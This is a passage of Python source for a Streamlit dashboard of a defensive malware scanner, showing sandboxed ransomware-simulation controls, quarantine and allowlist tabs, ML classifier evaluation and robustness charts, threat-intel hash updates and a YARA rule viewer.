                            _t.sleep(0.25)
                    st.rerun()
    with c2, st.container(border=True):
        st.markdown("### 🧪 Safe ransomware simulation")
        st.caption("Creates 25 dummy reports in `demo_sandbox/`, then 'encrypts' them with random bytes, "
                   "renames them to `.locked` and touches a canary file. It never touches anything outside "
                   "the sandbox. Start protection on the sandbox first.")
        sandbox_watched = running and wfolder and Path(wfolder).resolve() == behavior.DEMO_DIR.resolve()
        b1, b2 = st.columns(2)
        if b1.button("☣️ Run simulation", disabled=not sandbox_watched,
                     help=None if sandbox_watched else "Start protection on the demo sandbox first"):
            n = behavior.simulate_ransomware()
            st.toast(f"Simulated encryption of {n} dummy files. Watch the alerts below.")
        if b2.button("♻️ Reset sandbox"):
            behavior.reset_demo()
            st.toast("Sandbox reset with clean dummy files.")

    @live_fragment
    def live_alerts():
        ev = load_events()
        al = ev[ev["action"].isin(["alert", "lockdown"])].copy() if len(ev) else ev
        lock = al[al["action"] == "lockdown"] if len(al) else al
        if len(lock):
            lt = pd.to_datetime(lock.iloc[-1]["time"])
            remaining = (lt + pd.Timedelta(seconds=behavior.LOCKDOWN_SECONDS) - pd.Timestamp.now()).total_seconds()
            if remaining > 0 and watcher_status()[0]:
                st.error(f"🛑 **LOCKDOWN active** for another {int(remaining // 60)} min {int(remaining % 60)} s: "
                         f"{lock.iloc[-1]['reason']}")
        st.markdown("#### Behaviour alerts")
        al = al[al["action"] == "alert"] if len(al) else al
        if not len(al):
            st.info("No behaviour alerts yet.")
            return
        sev_icon = {"critical": "🛑 Critical", "high": "🔴 High", "medium": "🟠 Medium"}
        show_table(pd.DataFrame({
            "Time": al["time"].astype(str).str.replace("T", " "),
            "Severity": al["severity"].map(sev_icon).fillna("🟠 Medium"),
            "Indicator": al["indicator"].fillna("burst"),
            "What happened": al["reason"],
        }).iloc[::-1].head(100))
        wl = config.BASE / "watcher.log"
        if wl.exists():
            with st.expander("Watcher console output"):
                st.code("\n".join(wl.read_text(encoding="utf-8", errors="ignore").splitlines()[-40:]) or "(empty)")

    live_alerts()


# --------------------------------------------------------------- Quarantine
@live_fragment
def quarantine_tab():
    items = vault.items()
    st.caption("Quarantined files are stored **scrambled** (XOR-encoded) and read-only, so they can't be run by "
               "accident. Restoring verifies the SHA-256 and puts the file back where it came from. "
               "If a file was blocked by mistake, use **Restore & trust**."
               + (" In the public demo this list is read-only." if DEMO else ""))
    if not items:
        st.info("Quarantine is empty.")
    for it in items:
        with st.container(border=True):
            c1, c2, c3, c4 = st.columns([5, 1, 1.5, 1])
            c1.markdown(f"**{html.escape(it['name'])}**  \n{human_bytes(it['size'])} · quarantined "
                        f"{str(it['quarantined']).replace('T', ' ')}"
                        + (" · legacy format" if it.get("legacy") else ""))
            if it.get("reason"):
                c1.caption(it["reason"])
            if it.get("original_path") and not DEMO:
                c1.caption(f"From: `{it['original_path']}`")
            action = None
            if DEMO:
                continue
            if c2.button("Restore", key=f"r_{it['id']}"):
                action = "restore"
            if c3.button("Restore & trust", key=f"t_{it['id']}",
                         help="Put it back AND add it to the allowlist (false positive)"):
                action = "trust"
            if c4.button("Delete", key=f"d_{it['id']}"):
                action = "delete"
            if action:
                digest = vault.sha256_of(it["id"])
                if action == "delete":
                    vault.delete(it["id"])
                    log_event({"action": "deleted", "file": it["name"], "sha256": digest})
                else:
                    dest = vault.restore(it["id"])
                    log_event({"action": "restored", "file": it["name"], "sha256": digest,
                                 "restored_to": str(dest)})
                    if action == "trust":
                        allowlist.add(digest, it["name"], "restored from quarantine as a false positive")
                        log_event({"action": "allowlisted", "file": it["name"], "sha256": digest})
                st.rerun()


with tab_quar:
    quarantine_tab()


# ---------------------------------------------------------------- Allowlist
@live_fragment
def allowlist_tab():
    st.caption("Files on this list are **always allowed**, even if a rule or the AI would flag them. "
               "Only add files you are sure are safe.")
    entries = allowlist.load()
    if not entries:
        st.info("The allowlist is empty." if DEMO else
                "Your allowlist is empty. Mark a file as safe from the **Scan files** tab, "
                "or add a SHA-256 hash below.")
    for sha, e in entries.items():
        with st.container(border=True):
            c1, c2 = st.columns([6, 1])
            c1.markdown(f"**{html.escape(e.get('name') or '(unnamed)')}**  \n`{sha[:20]}…` · added "
                        f"{str(e.get('added', '?')).replace('T', ' ')}"
                        + (f" · {e['note']}" if e.get("note") else ""))
            if not DEMO and c2.button("Remove", key=f"rm_{sha}"):
                allowlist.remove(sha)
                log_event({"action": "allowlist_removed", "file": e.get("name", ""), "sha256": sha})
                st.rerun()
    if DEMO:
        st.caption("The allowlist is shared by everyone using this server, so it's read-only in the public demo.")
        return
    with st.expander("➕ Add a file by its SHA-256 hash"):
        h = st.text_input("SHA-256 (64 characters)", key="al_hash")
        n = st.text_input("Name (optional)", key="al_name")
        if st.button("Add to allowlist", key="al_add"):
            try:
                allowlist.add(h, n, "added manually")
                log_event({"action": "allowlisted", "file": n, "sha256": h.strip().lower()})
                st.rerun()
            except ValueError as err:
                st.error(str(err))


with tab_allow:
    allowlist_tab()


# ---------------------------------------------------------------- Model lab
with tab_lab:
    reps = {p.stem.replace("model_comparison_", ""): load_report(p.name)
            for p in sorted(config.REPORTS.glob("model_comparison_*.json"))}
    reps = {k: v for k, v in reps.items() if v}
    if not reps:
        st.info("No experiments yet. Run `python train_model.py` (and `python robustness.py`).")
    else:
        b = scanner.get_bundle() or {}
        deployed = b.get("profile", "") + ("_goodware" if b.get("goodware_used") else "")
        names = list(reps)
        pick = st.radio("Experiment", names, horizontal=True,
                        index=names.index(deployed) if deployed in names else 0,
                        format_func=lambda k: {"ensemble_goodware": "Ensemble + goodware",
                                               "ensemble": "Ensemble", "full": "All 51 header fields",
                                               "robust": "Robust (cosmetic fields removed)",
                                               "robust_goodware": "Robust + goodware",
                                               "full_goodware": "All fields + goodware"}.get(k, k)
                        + ("  · deployed" if k == deployed else ""))
        R = reps[pick]
        models = R["models"]
        best = R["best"]
        bm = models[best]
        st.caption(f"{R['n_train']:,} training files · {R['n_test']:,} held-out test files · "
                   f"{R['n_features']} features · generated {R['generated'].replace('T', ' ')}")
        m1, m2, m3, m4, m5 = st.columns(5)
        m1.metric("Best model", best)
        m2.metric("Accuracy", f"{bm['accuracy']:.2%}")
        m3.metric("ROC AUC", f"{bm['roc_auc']:.4f}")
        m4.metric("False alarms", bm["confusion"]["fp"], help="Benign test files flagged (threshold 50%)")
        m5.metric("Missed malware", bm["confusion"]["fn"], help="Malware test files not flagged")

        st.markdown("#### Model comparison")
        tbl = pd.DataFrame([{
            "Model": ("⭐ " if n == best else "") + n, "CV ROC AUC": f"{m['cv_roc_auc_mean']:.4f} ± {m['cv_roc_auc_std']:.4f}",
            "Accuracy": m["accuracy"], "Precision": m["precision"], "Recall": m["recall"], "F1": m["f1"],
            "ROC AUC": m["roc_auc"], "False alarms": m["confusion"]["fp"], "Missed": m["confusion"]["fn"],
            **({"Unseen-vendor false alarms": f"{m['goodware_fp_rate']:.1%}"} if "goodware_fp_rate" in m else {}),
            "Train (s)": m["train_seconds"]} for n, m in models.items()])
        show_table(tbl, column_config={k: st.column_config.NumberColumn(format="%.4f")
                                       for k in ["Accuracy", "Precision", "Recall", "F1", "ROC AUC"]})
        st.caption("Model chosen by 5-fold cross-validated ROC AUC on the training data only; the test set is "
                   "used once, for these final numbers.")

        l, r = st.columns(2)
        with l:
            fig = go.Figure()
            for i, (n, m) in enumerate(models.items()):
                fig.add_trace(go.Scatter(x=m["roc"]["fpr"], y=m["roc"]["tpr"], mode="lines",
                                         name=f"{n} (AUC {m['roc_auc']:.3f})", line=dict(color=SERIES[i], width=2),
                                         hovertemplate=n + "<br>false alarm rate %{x:.3f}<br>detection rate %{y:.3f}<extra></extra>"))
            fig.add_trace(go.Scatter(x=[0, 1], y=[0, 1], mode="lines", name="Random guess", showlegend=False,
                                     line=dict(color="rgba(128,128,128,.6)", dash="dot", width=1), hoverinfo="skip"))
            fig.update_layout(title="ROC curves (zoomed in)", height=430,
                              xaxis=dict(title="False alarm rate", range=[0, 0.2]),
                              yaxis=dict(title="Detection rate", range=[0.7, 1.005]),
                              legend=dict(orientation="h", y=-0.22, x=0, yanchor="top"),
                              margin=dict(t=50, b=10, l=10, r=10))
            show_chart(fig, key="lab_roc")
        with r:
            th = pd.DataFrame(bm["thresholds"])
            fig = go.Figure()
            fig.add_trace(go.Scatter(x=th["threshold"] * 100, y=th["false_positives"], name="False alarms",
                                     mode="lines+markers", line=dict(color=SERIES[0], width=2), marker=dict(size=8),
                                     hovertemplate="threshold %{x:.0f}%<br>%{y} benign files flagged<extra></extra>"))
            fig.add_trace(go.Scatter(x=th["threshold"] * 100, y=th["missed_malware"], name="Missed malware",
                                     mode="lines+markers", line=dict(color=SERIES[1], width=2), marker=dict(size=8),
                                     hovertemplate="threshold %{x:.0f}%<br>%{y} malware files missed<extra></extra>"))
            for t, lab in [(config.WARN_THRESHOLD, "warn"), (config.BLOCK_THRESHOLD, "block")]:
                fig.add_vline(x=t * 100, line=dict(color="rgba(128,128,128,.6)", dash="dash", width=1),
                              annotation_text=lab, annotation_position="top")
            fig.update_layout(title="Threshold trade-off", height=430,
                              hovermode="x unified", xaxis=dict(title="AI threshold (%)"),
                              yaxis=dict(title=f"Test files (of {R['n_test']:,})"),
                              legend=dict(orientation="h", y=-0.22, x=0, yanchor="top"),
                              margin=dict(t=50, b=10, l=10, r=10))
            show_chart(fig, key="lab_thr")

        l, r = st.columns(2)
        with l:
            c = bm["confusion"]
            z = [[c["tn"], c["fp"]], [c["fn"], c["tp"]]]
            fig = go.Figure(go.Heatmap(z=z, x=["Predicted benign", "Predicted malware"],
                                       y=["Actually benign", "Actually malware"], colorscale=[[0, "#cce3fd"], [1, "#1757ac"]],
                                       showscale=False, text=[[f"{v:,}" for v in row] for row in z],
                                       texttemplate="%{text}", textfont=dict(size=20),
                                       hovertemplate="%{y} / %{x}: %{z:,}<extra></extra>", xgap=2, ygap=2))
            fig.update_layout(title="Confusion matrix", height=340, yaxis=dict(autorange="reversed"),
                              margin=dict(t=50, b=10, l=10, r=10))
            show_chart(fig, key="lab_cm")
        with r:
            imp = pd.Series(R["importances"]).head(12)[::-1]
            from explain import friendly
            fig = go.Figure(go.Bar(x=imp.values, y=[friendly(k)[0] for k in imp.index], orientation="h",
                                   marker_color=SERIES[0], customdata=list(imp.index),
                                   hovertemplate="%{y} (%{customdata})<br>importance %{x:.4f}<extra></extra>"))
            fig.update_layout(title="What the model relies on most", height=340, bargap=.35,
                              margin=dict(t=50, b=10, l=10, r=10))
            show_chart(fig, key="lab_imp")

        if R.get("goodware"):
            g = R["goodware"]
            st.markdown("#### Real-world false alarms: signed software from unseen publishers")
            fig = go.Figure()
            fig.add_trace(go.Bar(x=["Would warn (≥ 50%)", "Would block (≥ 80%)"],
                                 y=[g["before"] * 100, g["before_block"] * 100], name="Dataset only",
                                 marker_color=SERIES[1], texttemplate="%{y:.1f}%", textposition="outside"))
            fig.add_trace(go.Bar(x=["Would warn (≥ 50%)", "Would block (≥ 80%)"],
                                 y=[g["after"] * 100, g["after_block"] * 100], name="+ goodware",
                                 marker_color=SERIES[0], texttemplate="%{y:.1f}%", textposition="outside"))
            fig.update_layout(barmode="group", height=360, yaxis=dict(title="% of benign programs flagged"),
                              legend=dict(orientation="h", y=-0.15, x=0, yanchor="top"), bargap=.3,
                              bargroupgap=.08, margin=dict(t=40, b=10, l=10, r=10))
            show_chart(fig, key="lab_gw")
            st.caption(f"{g['n_programs']:,} validly signed programs whose publishers were held out of training. "
                       "The original dataset's benign files are mostly Windows system files, so third-party "
                       "software looked 'unusual'. Adding verified goodware from other publishers fixes much of that.")

    rob = load_report("robustness.json")
    st.markdown("#### Can attackers evade the AI by editing headers?")
    if not rob:
        st.info("Run `python robustness.py` to test this.")
    else:
        order = ["none", "fake_timestamp", "linker_version", "os_image_versions", "checksum", "dos_header",
                 "all_cosmetic", "adaptive_cosmetic", "mimicry_plus"]
        fig = go.Figure()
        for i, (prof, lab) in enumerate([("full", "All 51 fields"), ("robust", "Robust (cosmetic fields removed)"),
                                         ("ensemble", "Ensemble (deployed design)")]):
            pr = rob["profiles"].get(prof)
            if not pr:
                continue
            fig.add_trace(go.Bar(y=[rob["labels"][k] for k in order], x=[pr["detection_after"][k] * 100 for k in order],
                                 name=lab, orientation="h", marker_color=SERIES[i],
                                 hovertemplate="%{y}<br>" + lab + ": %{x:.1f}% still detected<extra></extra>"))
        fig.update_layout(barmode="group", height=560, xaxis=dict(title="% of detected malware still detected",
                                                                  range=[0, 105]),
                          yaxis=dict(autorange="reversed"), bargap=.3, bargroupgap=.08,
                          legend=dict(orientation="h", y=-0.1, x=0, yanchor="top"),
                          margin=dict(t=20, b=10, l=10, r=10))
        show_chart(fig, key="lab_rob")
        full, robp = rob["profiles"]["full"]["detection_after"], rob["profiles"]["robust"]["detection_after"]
        st.markdown(
            f"- Faking only the **build date** lets **{(1 - full['fake_timestamp']) * 100:.0f}%** of detected malware "
            f"slip past the all-fields model; an adaptive attacker editing cosmetic fields evades "
            f"**{(1 - full['adaptive_cosmetic']) * 100:.0f}%**.\n"
            f"- The **robust** model ignores fields that can be changed freely, so the same edits have "
            f"**no effect** (still {robp['all_cosmetic'] * 100:.0f}% detected) for a small accuracy cost "
            f"({rob['profiles']['full']['accuracy']:.2%} → {rob['profiles']['robust']['accuracy']:.2%}).\n"
            f"- An attacker who also rewrites loader fields (security flags, stack/heap sizes) beats **both** "
            f"({robp['mimicry_plus'] * 100:.0f}% detected). Header features alone are not enough, which is why "
            "the signature, heuristic, archive and behaviour layers exist (defense in depth).")
        ens = rob["profiles"].get("ensemble")
        if ens:
            e = ens["detection_after"]
            st.markdown(
                f"- The deployed **ensemble** averages both models: {ens['accuracy']:.2%} clean accuracy and "
                f"still **{e['all_cosmetic'] * 100:.0f}%** detected after all cosmetic edits "
                f"({e['adaptive_cosmetic'] * 100:.0f}% against the adaptive attacker).")


# ------------------------------------------------------------ Intel & rules
with tab_intel:
    l, r = st.columns(2)
    with l, st.container(border=True):
        st.markdown("### ☣️ Threat intelligence")
        meta = threatintel.meta()
        st.metric("Known-bad hashes", f"{threatintel.count():,}")
        st.caption(f"Last update: {str(meta.get('last_update', 'never')).replace('T', ' ')}"
                   + (f" from {meta['last_source']}" if meta.get("last_source") else ""))
        if DEMO:
            st.caption("Updating the threat list and adding hashes are disabled in the public demo.")
        elif st.button("📥 Update from MalwareBazaar",
                     help="Downloads recent malware SHA-256 hashes (not samples) from abuse.ch. Needs a free Auth-Key "
                          "(https://auth.abuse.ch/) in MALWAREBAZAAR_AUTH_KEY or a file named abuse_ch.key."):
            try:
                with st.spinner("Downloading…"):
                    n = threatintel.update()
                log_event({"action": "intel_updated", "reason": f"{n} new hashes from MalwareBazaar"})
                st.success(f"Added {n:,} new hashes.")
            except Exception as e:
                st.error(f"Update failed: {e}")
        if not DEMO:
            with st.form("add_hash"):
                h = st.text_input("Add a SHA-256 manually")
                lab = st.text_input("Threat name (optional)")
                if st.form_submit_button("Add to threat list"):
                    try:
                        threatintel.add(h, lab or "added manually")
                        st.success("Added.")
                    except ValueError as e:
                        st.error(str(e))
    with r, st.container(border=True):
        st.markdown("### 🔏 Engine self-protection")
        integ = integrity.verify()
        if integ["status"] == "ok":
            st.success(f"All engine files match the sealed fingerprints (sealed {integ['sealed'].replace('T', ' ')}).")
        elif integ["status"] == "tampered":
            st.error("Changed since sealing: " + ", ".join(integ["changed"]) +
                     ". If you changed them yourself, re-seal.")
        else:
            st.warning("Not sealed yet. Sealing records fingerprints of the scanner's own code, rules and "
                       "model so tampering (e.g. malware disabling a rule) is detected.")
        if not DEMO and st.button("Seal engine files now"):
            integrity.seal()
            log_event({"action": "integrity_sealed"})
            st.rerun()

    st.markdown(f"### 🔎 YARA rules · {yara_engine.rule_count()} rules · engine: {yara_engine.backend_name()}")
    import re as _re
    text = config.RULES_PATH.read_text(encoding="utf-8")
    rows = []
    for name, body in _re.findall(r"rule\s+(\w+)[^{]*\{(.*?)\n\}", text, _re.S):
        meta = dict(_re.findall(r'(\w+)\s*=\s*"([^"]*)"', body.split("strings:")[0]))
        rows.append({"Rule": name, "Action": "🚨 block" if meta.get("action", "block") == "block" else "⚠️ warn",
                     "Family": meta.get("family", ""), "Description": meta.get("description", "")})
    show_table(pd.DataFrame(rows))
    st.caption("**block** rules are definitive and quarantine immediately. **warn** rules are hunting hints that "
               "add heuristic points (they flag things also found in legitimate software, such as packers).")
    with st.expander("View rules.yar"):
        st.code(text, language="c")
